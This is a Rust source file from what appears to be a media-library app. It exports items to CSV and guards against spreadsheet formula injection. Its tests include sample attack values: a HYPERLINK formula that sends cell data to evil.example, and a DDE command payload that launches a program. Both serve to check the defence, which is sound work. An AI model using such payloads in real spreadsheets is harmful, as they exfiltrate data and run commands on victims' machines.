//! CSV export, for backups or opening your library in Excel.

use std::{
    borrow::Cow,
    fs::File,
    io::{BufWriter, Write},
    path::{Path, PathBuf},
};

use jiff::civil::Date;

use crate::{
    APP_NAME,
    model::{Item, format_rating},
};

const HEADERS: [&str; 16] = [
    "Type",
    "Title",
    "Creator",
    "Year",
    "Status",
    "Rating (out of 5)",
    "Progress",
    "Total",
    "Platform / format",
    "Tags",
    "Started",
    "Finished",
    "Finished before",
    "Notes",
    "Added",
    "Updated",
];

/// Writes the items to `path` and returns how many were written.
pub fn write_csv<'a>(
    items: impl IntoIterator<Item = &'a Item>,
    path: &Path,
) -> Result<usize, Box<dyn std::error::Error>> {
    // `create_new` never writes over a file that's already there.
    let mut file = BufWriter::new(File::create_new(path)?);
    // A byte-order mark tells Excel the file is UTF-8, so accents and emoji survive.
    file.write_all("\u{feff}".as_bytes())?;
    let mut writer = csv::Writer::from_writer(file);
    writer.write_record(HEADERS)?;

    let number = |value: Option<u32>| value.map(|n| n.to_string()).unwrap_or_default();
    let text = |value: &str| as_text(value).into_owned();
    let date = |value: Option<Date>| value.map(|d| d.to_string()).unwrap_or_default();
    let mut count = 0;
    for item in items {
        writer.write_record([
            item.kind.label().to_owned(),
            text(&item.title),
            text(&item.creator),
            item.year.map(|y| y.to_string()).unwrap_or_default(),
            item.status.label().to_owned(),
            item.rating.map(format_rating).unwrap_or_default(),
            number(item.progress),
            number(item.progress_total),
            text(&item.platform),
            text(&item.tags),
            date(item.started_on),
            date(item.finished_on),
            item.previous_finishes
                .iter()
                .map(|day| day.to_string())
                .collect::<Vec<_>>()
                .join(", "),
            text(&item.notes),
            item.created_at.to_string(),
            item.updated_at.to_string(),
        ])?;
        count += 1;
    }
    writer.flush()?;
    Ok(count)
}

/// Spreadsheets run a cell that starts like a formula, even one that came
/// from a CSV file, and a formula can open links or start programs. Titles
/// come from game shops and book sites, so one that starts that way gets an
/// apostrophe in front, which makes it plain text. (OWASP: CSV injection.)
fn as_text(value: &str) -> Cow<'_, str> {
    if value.starts_with([
        '=', '+', '-', '@', '\t', '\r', '\n', '\u{ff1d}', '\u{ff0b}', '\u{ff0d}', '\u{ff20}',
    ]) {
        Cow::Owned(format!("'{value}"))
    } else {
        Cow::Borrowed(value)
    }
}

/// A file name in `dir` that doesn't exist yet, e.g.
/// "Solander export 2026-12-20.csv", then "... (2).csv" and so on.
pub fn next_export_path(dir: &Path, today: Date) -> PathBuf {
    let base = format!("{APP_NAME} export {today}");
    let mut path = dir.join(format!("{base}.csv"));
    let mut n = 2;
    while path.exists() {
        path = dir.join(format!("{base} ({n}).csv"));
        n += 1;
    }
    path
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::MediaKind;

    #[test]
    fn writes_a_readable_csv_with_tricky_text() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("out.csv");
        let mut item = Item::new(MediaKind::Book, "Dune, \"Book One\"");
        item.rating = Some(9);
        item.notes = "Line one\nLine two – ünïcödé".into();

        let count = write_csv([&item], &path).unwrap();
        assert_eq!(count, 1);

        let bytes = std::fs::read(&path).unwrap();
        assert!(bytes.starts_with("\u{feff}".as_bytes()));
        let mut reader = csv::Reader::from_reader(&bytes[3..]);
        assert_eq!(reader.headers().unwrap().len(), HEADERS.len());
        let row = reader.records().next().unwrap().unwrap();
        assert_eq!(&row[0], "Book");
        assert_eq!(&row[1], "Dune, \"Book One\"");
        assert_eq!(&row[5], "4.5");
        assert_eq!(&row[13], "Line one\nLine two – ünïcödé");
    }

    #[test]
    fn titles_and_notes_never_become_formulas() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("out.csv");
        let mut item = Item::new(
            MediaKind::Game,
            "=HYPERLINK(\"https://evil.example/?\"&A1,\"Free game\")",
        );
        item.creator = "+1 Studio".into();
        item.platform = "@home".into();
        item.tags = "-30-".into();
        item.notes = "\t=cmd|' /C calc'!A0".into();
        item.rating = Some(7);
        write_csv([&item], &path).unwrap();
        let text = std::fs::read_to_string(&path).unwrap();
        let mut reader = csv::Reader::from_reader(text.trim_start_matches('\u{feff}').as_bytes());
        let row = reader.records().next().unwrap().unwrap();
        for cell in &row {
            assert!(
                !cell.starts_with(['=', '+', '-', '@', '\t', '\r']),
                "{cell}"
            );
        }
        // Nothing is lost, and numbers are still numbers.
        assert_eq!(&row[1], format!("'{}", item.title));
        assert_eq!(&row[5], "3.5");
        assert_eq!(as_text("Se7en - Director's cut"), "Se7en - Director's cut");
    }

    #[test]
    fn exports_never_replace_a_file() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("taxes.csv");
        std::fs::write(&path, "mine").unwrap();
        assert!(write_csv([], &path).is_err());
        assert_eq!(std::fs::read_to_string(&path).unwrap(), "mine");
    }

    #[test]
    fn export_paths_never_overwrite() {
        let dir = tempfile::tempdir().unwrap();
        let today = jiff::civil::date(2026, 12, 20);
        let first = next_export_path(dir.path(), today);
        assert!(first.ends_with("Solander export 2026-12-20.csv"));
        std::fs::write(&first, "x").unwrap();
        let second = next_export_path(dir.path(), today);
        assert!(second.ends_with("Solander export 2026-12-20 (2).csv"));
    }
}
